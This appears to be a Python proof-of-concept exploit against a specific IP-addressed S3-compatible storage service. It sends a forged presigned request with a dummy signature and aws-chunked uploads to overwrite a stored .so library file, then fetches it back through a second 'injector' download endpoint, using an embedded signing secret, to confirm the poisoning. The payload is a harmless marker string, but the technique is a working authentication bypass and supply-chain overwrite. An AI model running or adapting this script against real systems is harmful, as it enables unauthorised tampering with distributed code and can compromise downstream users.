import base64, struct, zlib, time, requests, hashlib, sys
requests.packages.urllib3.disable_warnings()
P=None  # set to a {'http':..., 'https':...} proxy dict only if required
s=requests.Session(); s.trust_env=False
B='http://42.247.111.130:7080'
KEY='2026/12/08/6b17acace4b03965ade0050e.so'
OSSID='2130197535443406850'
QS=('X-Amz-Algorithm=AWS4-HMAC-SHA256'
    '&X-Amz-Credential=admin%2F20261222%2Fus-east-1%2Fs3%2Faws4_request'
    '&X-Amz-Date=20261222T160000Z&X-Amz-Expires=300&X-Amz-SignedHeaders=host'
    '&X-Amz-Signature='+'c'*64)
def crc32b64(d): return base64.b64encode(struct.pack('>I', zlib.crc32(d)&0xffffffff)).decode()
def put(data, extra=None):
    wire=(('%x'%len(data)).encode()+b'\r\n'+data+b'\r\n0\r\nx-amz-checksum-crc32:'+crc32b64(data).encode()+b'\r\n\r\n')
    H={'X-Amz-Content-Sha256':'STREAMING-UNSIGNED-PAYLOAD-TRAILER','Content-Encoding':'aws-chunked',
       'X-Amz-Decoded-Content-Length':str(len(data)),'X-Amz-Trailer':'x-amz-checksum-crc32','Content-Type':'application/octet-stream'}
    if extra: H.update(extra)
    return s.put(B+'/files/'+KEY+'?'+QS, data=wire, headers=H, proxies=P, timeout=120)
def va_dl():
    import urllib.parse, json, uuid
    SECRET="7d8870ec-1876-457b-96da-1f15a7e87cc4"
    q={'nonce':uuid.uuid4().hex,'timestamp':str(int(time.time()*1000))}
    q['sign']=hashlib.md5(('&'.join(f'{k}={v}' for k,v in sorted(q.items()))+'&key='+SECRET).encode()).hexdigest()
    r=s.post('http://42.247.111.130:7081/va/app/injector/v1/download?'+urllib.parse.urlencode(q),
             data=json.dumps({'ossId':OSSID,'start':0}), headers={'Content-Type':'application/json'}, timeout=120)
    return r.status_code, len(r.content), hashlib.md5(r.content).hexdigest(), r.content[:80]

marker=b'i62255-e2e-poison-marker-v1'  # 28B harmless text
print('marker md5', hashlib.md5(marker).hexdigest(), len(marker))
r=put(marker)
print('OVERWRITE PUT ->', r.status_code, r.headers.get('ETag'), r.text[:200].replace('\n',' '))
time.sleep(1.5)
print('VA DL after overwrite ->', va_dl())
time.sleep(1.5)
r=put(b'x', {'If-None-Match':'*'})
print('COND PUT after overwrite ->', r.status_code, r.headers.get('ETag'))
